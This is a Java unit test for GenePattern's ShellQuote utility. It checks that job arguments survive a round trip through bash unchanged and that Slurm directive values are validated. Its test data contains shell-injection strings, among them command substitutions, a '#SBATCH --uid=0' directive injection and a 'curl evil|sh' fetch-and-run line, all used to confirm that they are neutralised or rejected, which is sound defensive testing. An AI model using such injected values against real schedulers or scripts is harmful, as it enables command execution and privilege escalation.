/*******************************************************************************
 * Copyright (c) 2003-2026 Regents of the University of California and Broad Institute. All rights reserved.
 *******************************************************************************/
package org.genepattern.drm;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.fail;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

import org.junit.Assume;
import org.junit.Test;

/**
 * The Slurm runner writes the job's command line into a bash script with ShellQuote.join. Bash must
 * hand the program exactly the argument list GenePattern built, as the local executor does.
 */
public class TestShellQuote {

    @Test
    public void quote() {
        assertEquals("'abc'", ShellQuote.quote("abc"));
        assertEquals("''", ShellQuote.quote(""));
        assertEquals("''", ShellQuote.quote(null));
        assertEquals("'it'\\''s'", ShellQuote.quote("it's"));
        assertEquals("'$(id)'", ShellQuote.quote("$(id)"));
    }

    @Test
    public void join() {
        assertEquals(" 'python' 'run.py' '-o' 'a b.txt'",
                ShellQuote.join(Arrays.asList("python", "run.py", "-o", "a b.txt")));
        assertEquals("", ShellQuote.join(new ArrayList<String>()));
    }

    private static final List<String> TRICKY = Arrays.asList(
            "python", "/opt/genepattern/taskLib/Mod.1.2/run.py",
            "plain", "with space", "", "$(touch /tmp/gp_shellquote_pwned)", "`id`", "x;echo pwned", "a|b", "a&&b",
            "it's", "''", "\"double\"", "back\\slash", "*", "~", "$HOME", "${PATH}", "line1\nline2", "tab\there",
            "-e", "GP_JOB_DOCKER_IMAGE=genepattern/docker-java17:0.12", "--name=x y", "caf\u00e9", "!", "#not-a-comment");

    /** Run the quoted command line through real bash and read back the arguments it received. */
    @Test
    public void bashRoundTrip() throws Exception {
        final File bash = new File("/bin/bash");
        Assume.assumeTrue("needs /bin/bash", bash.canExecute());

        // printf '%s\0' prints each argument followed by a NUL byte
        final String script = "printf '%s\\0'" + ShellQuote.join(TRICKY);
        final Process p = new ProcessBuilder(bash.getPath(), "-c", script).redirectErrorStream(true).start();
        final InputStream in = p.getInputStream();
        final ByteArrayOutputStream out = new ByteArrayOutputStream();
        final byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) {
            out.write(buf, 0, n);
        }
        assertEquals("bash exit code", 0, p.waitFor());

        final String all = new String(out.toByteArray(), "UTF-8");
        final List<String> received = new ArrayList<String>(Arrays.asList(all.split("\0", -1)));
        // the output ends with a NUL, so the last element is the empty string after it
        assertEquals("", received.remove(received.size() - 1));
        assertEquals(TRICKY, received);
        if (new File("/tmp/gp_shellquote_pwned").exists()) {
            fail("bash ran a command from an argument");
        }
    }

    @Test
    public void directiveValues() {
        for (final String ok : Arrays.asList("shared", "gpu-shared", "a,b", "24:00:00", "1-00:00:00", "4G", "WHO_PAYS_FOR_THIS", "12345")) {
            assertEquals(ok, ShellQuote.checkDirectiveValue("v", ok));
        }
        for (final String bad : Arrays.asList("", "a b", "shared\n#SBATCH --uid=0", "x\ncurl evil|sh", "a;b", "$(id)", "a'b")) {
            try {
                ShellQuote.checkDirectiveValue("v", bad);
                fail("expected rejection: " + bad);
            }
            catch (IllegalArgumentException e) {
                // expected
            }
        }
        try {
            ShellQuote.checkDirectiveValue("v", null);
            fail("expected rejection: null");
        }
        catch (IllegalArgumentException e) {
            // expected
        }
    }
}
